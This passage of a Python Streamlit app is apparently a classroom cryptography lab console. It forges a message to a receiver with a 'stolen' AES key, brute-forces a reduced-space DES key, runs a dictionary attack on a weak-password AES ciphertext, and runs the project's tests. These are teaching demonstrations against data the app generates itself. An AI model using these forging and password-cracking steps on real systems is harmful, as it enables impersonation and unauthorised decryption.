            st.caption("Sent exactly as recorded — your voice, not the sender's "
                       "(recording needs http://localhost:8501).")
            replacement = audio_bytes_from(st.audio_input("Record the message to inject"))
        else:
            replacement = audio_bytes_from(st.file_uploader("Upload a WAV", type=["wav"]))
        if replacement:
            st.caption(f"Replacement: {len(replacement):,} bytes")
            st.audio(replacement, format="audio/wav")
            dest = st.session_state.get("recv_ip", RECEIVER_IP)
            dest_port = int(st.session_state.get("app_port", APP_PORT))
            if st.button(f"📤 Forge & send to receiver ({dest}:{dest_port})", type="primary"):
                try:
                    used = netcore.send_message(dest, dest_port, replacement, key=key,
                                                cipher=cipher)
                    st.session_state["resent"] = True
                    st.success(f"Forged message delivered to {dest}:{dest_port} "
                               f"with stolen key {used.hex()[:16]}…")
                except Exception as exc:
                    st.error(f"Send failed: {exc}")
    st.divider()
    with st.expander("💡 The defensive lesson"):
        st.markdown("With the symmetric key stolen, AES hides the data but proves nothing "
                    "about *who* sent it. **Fix:** per-sender RSA/ECDSA identity keys — the "
                    "sender signs, the receiver verifies. A stolen AES key can't forge a "
                    "signature, so this active attack would be detected.")

# ---------------------------------------------------------------------------
# PHASE 5 — BRUTE FORCE (break the encryption)
# ---------------------------------------------------------------------------
with tab5:
    st.subheader("Phase 5 — break the encryption by brute force")
    st.markdown(
        "Watch what brute force can and cannot break. A **weak cipher** (DES's "
        "56-bit key) and a **weak password** fall in seconds; **AES-256 with a "
        "random key** is untouchable. That is exactly why our attack *steals* the "
        "key instead of guessing it.")

    def _human_time(seconds):
        for name, size in (("years", 31_557_600), ("days", 86_400), ("hours", 3600),
                           ("minutes", 60), ("seconds", 1)):
            if seconds >= size:
                return f"{seconds / size:,.1f} {name}"
        return f"{seconds:.2g} seconds"

    if st.button("🚀 Run the brute-force demonstration", type="primary", key="bf_run"):
        # --- ① DES: a weak 56-bit cipher --------------------------------------
        st.markdown("### ① DES — a weak 56-bit cipher (we recover the key)")
        known = b"ATTACK!!"
        secret = get_random_bytes(8)
        ct = DES.new(secret, DES.MODE_ECB).encrypt(known)
        unknown_bits = 16
        fixed = int.from_bytes(secret, "big") & ~((1 << unknown_bits) - 1)
        space = 1 << unknown_bits
        ph = st.empty()
        t0 = time.time(); found = None; i = 0
        for i in range(space):
            cand = (fixed | i).to_bytes(8, "big")
            if DES.new(cand, DES.MODE_ECB).encrypt(known) == ct:
                found = cand; break
            if i % 3000 == 0:
                el = time.time() - t0; kps = (i + 1) / el / 1000 if el else 0
                with ph.container():
                    term_block("brute-forcing DES key (known-plaintext attack)",
                               f"      [{fmt(el)}] {i:,}/{space:,} keys tested "
                               f"({kps:6.1f} k/s)\n\n      trying key: {cand.hex()}",
                               running=True)
                time.sleep(0.03)
        el = time.time() - t0; rate = (i + 1) / el if el else (i + 1)
        ok = found is not None and DES.new(found, DES.MODE_ECB).decrypt(ct) == known
        with ph.container():
            term_block("brute-forcing DES key (known-plaintext attack)",
                       f"      KEY FOUND after {i + 1:,} tries in {el:.2f}s\n"
                       f"      key = {found.hex()}   decrypts the message: {ok}\n\n"
                       f"      full 2^56 search at this rate ≈ {_human_time(2 ** 56 / rate)}\n"
                       f"      (EFF 'Deep Crack' did the full key in 56 h in 1998 — "
                       f"DES was retired for this reason)", running=False)
        st.success(f"DES key recovered in {el:.2f}s — a 56-bit cipher is brute-forceable.")

        # --- ② AES-256 with a WEAK PASSWORD: dictionary attack ----------------
        st.markdown("### ② AES-256 with a WEAK PASSWORD — dictionary attack")
        st.caption("AES-256 is used correctly here; only the password is weak. "
                   "The attacker tries a word list — the cipher is never broken.")
        # ensure the demo's planted password is in the candidate list even if it
        # was removed from wordlist.txt (the file is a general famous-password list)
        words = load_wordlist() + [TARGET_PASSWORD]
        salt = get_random_bytes(16)
        k = PBKDF2(TARGET_PASSWORD, salt, dkLen=32, count=50_000, hmac_hash_module=SHA256)
        enc = AES.new(k, AES.MODE_GCM)
        secret_msg = b"Transfer $10,000 to account 55512345"
        blob, tag = enc.encrypt_and_digest(secret_msg); nonce = enc.nonce
        ph2 = st.empty(); recent = []; cracked = None; t0 = time.time()
        for n, guess in enumerate(words, 1):
            kk = PBKDF2(guess, salt, dkLen=32, count=50_000, hmac_hash_module=SHA256)
            try:
                pt = AES.new(kk, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(blob, tag)
                hit = True
            except ValueError:
                pt = None; hit = False
            recent.append(f"  {'✓' if hit else '✗'}  {guess}"); recent = recent[-9:]
            with ph2.container():
                lines = [f"      [{fmt(time.time() - t0)}] {n}/{len(words)} passwords tried",
                         "", f"      current guess: {guess}", "", "      recent:", *recent]
                if hit:
                    lines += ["", f"      PASSWORD FOUND → {guess}"]
                term_block("dictionary attack on the AES password",
                           "\n".join(lines), running=not hit)
            time.sleep(0.12)
            if hit:
                cracked = (guess, pt); break
        if cracked:
            g, pt = cracked
            st.success(f"🔑 Password cracked: **{g}** — AES wasn't broken, the weak "
                       f"password was.")
            term_block("decrypted secret",
                       f"password  = {g}\nplaintext = {pt.decode(errors='replace')}")
        else:
            st.warning("Password not in the list — a strong password resists this attack.")

        # --- ③ AES-256 with a RANDOM key: impossible --------------------------
        st.markdown("### ③ AES-256 with a RANDOM key — brute force is impossible")
        get_random_bytes(32)
        t0 = time.time(); tries = 50_000
        for _ in range(tries):
            AES.new(get_random_bytes(32), AES.MODE_ECB).encrypt(b"A" * 16)
        rate = tries / (time.time() - t0)
        rows = [f"      this machine: ~{rate:,.0f} AES keys/sec (one core)", ""]
        for bits in (56, 128, 256):
            rows.append(f"      2^{bits:<3} keys  ->  ~{_human_time(2 ** bits / rate)}")
        term_block("AES-256 brute-force time estimate", "\n".join(rows))
        st.info("2^256 is ~10^77 — far older than the universe. AES-256 cannot be "
                "brute-forced, so attackers steal the key (our project) or crack a weak "
                "password (above) — never the cipher itself.")

    with st.expander("📚 Sources / papers for the report"):
        st.markdown(
            "- **DES brute force:** EFF *Deep Crack* (1998); *Cracking DES*, O'Reilly 1998.\n"
            "- **AES weak-password recovery:** Hranický et al., *Experimental Evaluation "
            "of Password Recovery in Encrypted Documents*, SciTePress 2016.\n"
            "- **Weak key derivation:** OpenSSL `EVP_BytesToKey` weakness, Exploit-DB 41019.")

# ---------------------------------------------------------------------------
# PHASE 6 — TESTS (unit + integration, for the rubric)
# ---------------------------------------------------------------------------
with tab6:
    st.subheader("Phase 6 — unit & integration tests")
    st.markdown(
        "The rubric asks for **unit tests** (each function checked in isolation) and "
        "**integration tests** (the pieces working together over a real socket). "
        "Below is how each one is written; click **Run** to execute them live.")

    TESTS = [
        ("tests/test_crypto_core.py", "UNIT",
         "AES-256 and DES encrypt→decrypt round-trips, wrong-key rejection, "
         "tamper detection, nonce uniqueness, DES key size."),
        ("tests/test_protocol.py", "UNIT",
         "pack→unpack round-trip, 58-byte header, cipher-id survives, bad magic "
         "and truncated messages are rejected."),
        ("tests/test_netcore.py", "INTEGRATION",
         "a real Sender encrypts and sends over TCP to a real Receiver, which "
         "decrypts it — the full send/receive path."),
        ("tests/test_mitm_proxy.py", "INTEGRATION",
         "the MITM proxy sits between sender and receiver and is checked in both "
         "passive (eavesdrop) and active (forge) modes, end to end."),
    ]

    tests_root = _ROOT
    if st.button("▶ Run all tests", type="primary", key="run_tests"):
        with st.spinner("running pytest…"):
            try:
                p = subprocess.run(["uv", "run", "pytest", "-v"],
                                   cwd=tests_root, capture_output=True, text=True,
                                   timeout=180)
                out = (p.stdout or "") + (p.stderr or "")
                st.session_state["test_out"] = out
                st.session_state["test_rc"] = p.returncode
            except Exception as exc:  # noqa: BLE001
                st.session_state["test_out"] = f"could not run pytest: {exc}"
                st.session_state["test_rc"] = -1
    if "test_out" in st.session_state:
        rc = st.session_state.get("test_rc", -1)
        (st.success if rc == 0 else st.error)(
            "✅ all tests passed" if rc == 0 else f"pytest exited with code {rc}")
        # show just the summary line prominently, full log below
        tail = "\n".join(st.session_state["test_out"].strip().splitlines()[-25:])
        term_block("pytest output (tail)", tail)
        with st.expander("full pytest output"):
            st.code(st.session_state["test_out"], language="text")

    st.divider()
    st.markdown("### How the tests are written")
    for rel, kind, desc in TESTS:
        path = os.path.join(_ROOT, rel)
        badge = "🧪 UNIT" if kind == "UNIT" else "🔗 INTEGRATION"
        with st.expander(f"{badge} — {rel} — {desc}"):
            try:
                with open(path) as f:
                    st.code(f.read(), language="python")
            except FileNotFoundError:
                st.caption(f"(not found at {path} — run the console from the repo root)")
